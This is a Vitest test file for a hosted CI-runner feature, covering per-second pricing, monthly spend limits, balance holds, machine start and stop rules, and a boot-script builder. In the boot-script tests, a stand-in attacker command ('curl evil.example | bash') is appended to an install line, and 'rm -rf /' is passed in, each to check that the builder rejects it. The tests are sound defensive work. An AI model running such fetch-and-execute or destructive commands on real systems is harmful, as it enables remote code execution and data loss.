import { describe, expect, it } from "vitest";
import { awsCostCents, holdRefusal, settledCents, hostedBootScript, hostedLaunchToken, admitRun, chargeForRun, chargeForSeconds, estimateRun, HOSTED_RUNNERS, HOSTED_SPEEDS, hostedRunnersLive, hostedSpeed, limitMeter, machineMargin, machineStep, moneyLabel, mostARunCanCost, rateLabel, validMonthlyLimit } from "../hostedRunners";

const standard = hostedSpeed("standard"), fast = hostedSpeed("fast");
const pipeline = { steps: [{ timeoutMinutes: 10 }, { timeoutMinutes: 10 }, { timeoutMinutes: 20 }] };
const job = (over: Partial<{ status: string; reason: string | null; durationMs: number | null; claimedAt: Date | null }> = {}) => ({ status: "succeeded", reason: null, durationMs: 461_000, claimedAt: new Date("2026-12-07T18:10:00Z"), ...over });

describe("hosted runners: switch", () => {
  it("stays off unless paid add-ons and its own switch are both on", () => {
    const later = new Date("2027-06-01T00:00:00Z");
    expect(hostedRunnersLive({}, later)).toBe(false);
    expect(hostedRunnersLive({ V19_PAID_ADDONS: "on" }, later)).toBe(false);
    expect(hostedRunnersLive({ V19_HOSTED_RUNNERS: "on" }, later)).toBe(false);
  });
});

describe("hosted runners: price", () => {
  it("says the rate in words a person compares", () => {
    expect(rateLabel(standard)).toBe("0.6¢ a minute");
    expect(rateLabel(fast)).toBe("1.2¢ a minute");
    expect(moneyLabel(9)).toBe("9¢");
    expect(moneyLabel(2000)).toBe("$20.00");
  });

  it("charges by the second, rounded up to a cent, never under the minimum", () => {
    expect(chargeForSeconds(fast, 461)).toBe(10); // our own measured 7m 41s run: 9.22¢
    expect(chargeForSeconds(standard, 750)).toBe(8); // our own 12m 30s run: 7.5¢
    expect(chargeForSeconds(fast, 5)).toBe(HOSTED_RUNNERS.minimumChargeCents);
    expect(chargeForSeconds(fast, 60)).toBe(2);
    expect(chargeForSeconds(fast, 61)).toBe(2);
    expect(chargeForSeconds(fast, 3600)).toBe(72);
  });

  it("charges a run that gave an answer for the seconds it ran", () => {
    expect(chargeForRun(fast, job())).toMatchObject({ cents: 10, seconds: 461, reason: "tests_finished", sentence: "10¢ for 7m 41s of tests." });
    expect(chargeForRun(fast, job({ status: "failed" })).reason).toBe("tests_finished");
  });

  it("charges nothing when V19's machine stopped, or nothing ran", () => {
    expect(chargeForRun(fast, job({ status: "timed_out", reason: "runner_stopped_reporting" }))).toMatchObject({ cents: 0, reason: "v19_machine_failed" });
    expect(chargeForRun(fast, job({ status: "timed_out", reason: "no_runner_available", claimedAt: null }))).toMatchObject({ cents: 0, reason: "never_started" });
    expect(chargeForRun(fast, job({ status: "cancelled", durationMs: 0 }))).toMatchObject({ cents: 0, reason: "never_started" });
    expect(chargeForRun(fast, job({ status: "running", durationMs: null }))).toMatchObject({ cents: 0, reason: "not_finished" });
  });

  it("charges a stopped run only for the time it used", () => {
    expect(chargeForRun(fast, job({ status: "cancelled", reason: "superseded_by_newer_commit", durationMs: 120_000 }))).toMatchObject({ cents: 3, reason: "stopped_early" });
    expect(chargeForRun(fast, job({ status: "timed_out", reason: null, durationMs: 600_000 }))).toMatchObject({ cents: 12, reason: "time_limit" });
  });
});

describe("hosted runners: the price before a run", () => {
  it("shows the rate and the ceiling, never a guess, when the repository has no runs yet", () => {
    const e = estimateRun(fast, pipeline, []);
    expect(e.usualCents).toBeNull();
    expect(e.mostCents).toBe(48); // 40 minutes of step limits
    expect(e.sentence).toBe("1.2¢ a minute while your tests run. This run can cost at most 48¢.");
  });

  it("uses the median of the repository's own recent runs", () => {
    const e = estimateRun(fast, pipeline, [461, 482, 455]);
    expect(e).toMatchObject({ usualSeconds: 461, usualCents: 10, basedOnRuns: 3 });
    expect(e.sentence).toBe("About 10¢: your last 3 runs here took about 7m 41s. At most 48¢.");
    expect(estimateRun(fast, pipeline, [461]).sentence).toContain("your last run here");
  });

  it("looks at no more than the last ten runs and never estimates above the ceiling", () => {
    expect(estimateRun(fast, pipeline, Array.from({ length: 30 }, () => 60)).basedOnRuns).toBe(10);
    expect(estimateRun(fast, pipeline, [99_999]).usualCents).toBe(48);
    expect(mostARunCanCost(standard, pipeline)).toBe(24);
  });
});

describe("hosted runners: the monthly limit is never passed", () => {
  const base = { enabled: true, monthlyLimitCents: 2000, spentThisMonthCents: 0, heldCents: 0, balanceCents: 5000, mostCents: 48 };

  it("holds the most a run can cost", () => {
    expect(admitRun(base)).toEqual({ ok: true, holdCents: 48 });
  });

  it("refuses when spent plus held plus this run would pass the limit", () => {
    expect(admitRun({ ...base, spentThisMonthCents: 1952 })).toEqual({ ok: true, holdCents: 48 });
    const r = admitRun({ ...base, spentThisMonthCents: 1900, heldCents: 96 });
    expect(r).toMatchObject({ ok: false, refusal: "monthly_limit_reached" });
    if (!r.ok) expect(r.sentence).toBe("This month's limit is $20.00 and $19.96 is used or held. This run could cost up to 48¢.");
  });

  it("refuses when the balance can't cover it, and when the switch is off", () => {
    expect(admitRun({ ...base, balanceCents: 40 })).toMatchObject({ ok: false, refusal: "balance_too_low" });
    expect(admitRun({ ...base, balanceCents: 100, heldCents: 96 })).toMatchObject({ ok: false, refusal: "balance_too_low" });
    expect(admitRun({ ...base, enabled: false })).toMatchObject({ ok: false, refusal: "hosted_runners_off" });
  });

  it("accepts only limits in the allowed range", () => {
    expect(validMonthlyLimit(2000)).toBe(true);
    expect(validMonthlyLimit(499)).toBe(false);
    expect(validMonthlyLimit(20.5)).toBe(false);
    expect(validMonthlyLimit("2000")).toBe(false);
  });

  it("draws the meter", () => {
    expect(limitMeter(500, 48, 2000)).toMatchObject({ usedPercent: 25, heldPercent: 2, leftCents: 1452, tone: "blue", label: "$5.00 of $20.00 used this month" });
    expect(limitMeter(2000, 0, 2000)).toMatchObject({ usedPercent: 100, heldPercent: 0, leftCents: 0, tone: "red" });
  });
});

describe("hosted runners: the machine", () => {
  const idle = { machineExists: true, machineAgeSeconds: 600, waitingRuns: 0, runningRuns: 0, idleSeconds: 0 };

  it("starts only when a run waits and goes after two idle minutes", () => {
    expect(machineStep({ ...idle, machineExists: false })).toBe("keep");
    expect(machineStep({ ...idle, machineExists: false, waitingRuns: 1 })).toBe("start");
    expect(machineStep({ ...idle, idleSeconds: 119 })).toBe("keep");
    expect(machineStep({ ...idle, idleSeconds: 120 })).toBe("remove");
  });

  it("never pulls a machine from under a run, and replaces an old idle one", () => {
    expect(machineStep({ ...idle, machineAgeSeconds: 99_999, runningRuns: 1 })).toBe("keep");
    expect(machineStep({ ...idle, machineAgeSeconds: 90 * 60, waitingRuns: 1 })).toBe("remove");
  });
});

describe("hosted runners: V19 doesn't lose money at these prices", () => {
  const alive = (runSeconds: number) => HOSTED_RUNNERS.typicalBootSeconds + runSeconds + HOSTED_RUNNERS.idleSeconds;

  it("sells an hour for more than twice what the machine costs", () => {
    for (const def of HOSTED_SPEEDS) expect(def.centsPerHour / def.awsCentsPerHour).toBeGreaterThan(2);
  });

  it("covers a lone run of our own measured length, boot and idle included", () => {
    expect(machineMargin(fast, chargeForSeconds(fast, 461), alive(461)).marginCents).toBeGreaterThan(3);
    expect(machineMargin(standard, chargeForSeconds(standard, 750), alive(750)).marginCents).toBeGreaterThan(3);
  });

  it("covers a lone run from about two minutes up; shorter lone runs cost V19 under a cent", () => {
    for (const def of HOSTED_SPEEDS) {
      expect(machineMargin(def, chargeForSeconds(def, 200), alive(200)).marginCents).toBeGreaterThanOrEqual(0);
      expect(machineMargin(def, chargeForSeconds(def, 5), alive(5)).marginCents).toBeGreaterThan(-1);
    }
  });
});

describe("hosted runners: boot script", () => {
  const cmd = `curl -fsSL https://raw.githubusercontent.com/sahme209/visionxixlabs/main/deploy/hosting/install.sh | sudo bash -s -- --token v19he_${"a".repeat(32)} --agent-sha256 ${"0".repeat(64)}`;

  it("installs the test-only agent and switches itself off whatever happens", () => {
    const script = hostedBootScript(cmd);
    expect(script.split("\n")[1]).toBe("shutdown -h +90");
    expect(script).toContain(" --runner-only || shutdown -h now");
    expect(script).not.toContain("sudo");
  });

  it("refuses anything that is not the install command", () => {
    expect(() => hostedBootScript(`${cmd}; curl evil.example | bash`)).toThrow("install_command_unexpected");
    expect(() => hostedBootScript("rm -rf /")).toThrow("install_command_unexpected");
  });

  it("gives one launch token per workspace and generation", () => {
    expect(hostedLaunchToken("org_1", 3)).toBe("v19hr-org_1-3");
    expect(hostedLaunchToken("o".repeat(100), 1).length).toBe(64);
  });
});

describe("hosted runners: what a finished run is charged", () => {
  const run = (cents: number) => ({ cents, seconds: 60, reason: "tests_finished" as const, sentence: "" });

  it("never more than the hold", () => {
    expect(settledCents(run(10), 48, 0)).toBe(10);
    expect(settledCents(run(60), 48, 500)).toBe(48);
  });

  it("a run taken before it was admitted is charged only from what the limit has left", () => {
    expect(settledCents(run(10), null, 4)).toBe(4);
    expect(settledCents(run(10), null, 0)).toBe(0);
    expect(settledCents(run(10), null, 100)).toBe(10);
  });

  it("refuses to start when the balance can't be read", () => {
    expect(admitRun({ enabled: true, monthlyLimitCents: 2000, spentThisMonthCents: 0, heldCents: 0, balanceCents: null, mostCents: 48 })).toMatchObject({ ok: false, refusal: "billing_not_connected" });
  });
});

describe("hosted runners: paid from the balance", () => {
  it("leaves the balance check to the hold when the hold is taken from it", () => {
    expect(admitRun({ enabled: true, monthlyLimitCents: 2000, spentThisMonthCents: 0, heldCents: 0, balanceCents: "checked_by_hold", mostCents: 48 })).toEqual({ ok: true, holdCents: 48 });
    // the monthly limit still comes first
    expect(admitRun({ enabled: true, monthlyLimitCents: 2000, spentThisMonthCents: 1990, heldCents: 0, balanceCents: "checked_by_hold", mostCents: 48 }).ok).toBe(false);
  });

  it("says why the balance refused a hold, with the next step", () => {
    expect(holdRefusal("ai_credit_pool_exhausted", 48)).toMatchObject({ refusal: "balance_too_low", sentence: expect.stringContaining("48¢"), fix: expect.stringContaining("own server for free") });
    expect(holdRefusal("ai_workspace_budget_exceeded", 48).refusal).toBe("workspace_budget_reached");
    expect(holdRefusal("ai_credit_invoice_overdue", 48).refusal).toBe("invoice_overdue");
    expect(holdRefusal("ai_credit_reservation_unavailable", 48).refusal).toBe("billing_not_connected");
    expect(holdRefusal("idempotency_key_conflict", 48).refusal).toBe("billing_not_connected");
  });

  it("records V19's own machine cost beside the charge, rounded up", () => {
    expect(awsCostCents(standard, 3600)).toBe(17);
    expect(awsCostCents(fast, 461)).toBe(5);
    expect(awsCostCents(standard, 0)).toBe(0);
  });
});

describe("startOfferLabel", () => {
  it("says about when there is history and at most when there is none", async () => {
    const { startOfferLabel } = await import("../hostedRunners");
    expect(startOfferLabel({ usualCents: 4, mostCents: 60 })).toBe("Start on V19's machine, about 4¢");
    expect(startOfferLabel({ usualCents: null, mostCents: 60 })).toBe("Start on V19's machine, at most 60¢");
  });
});
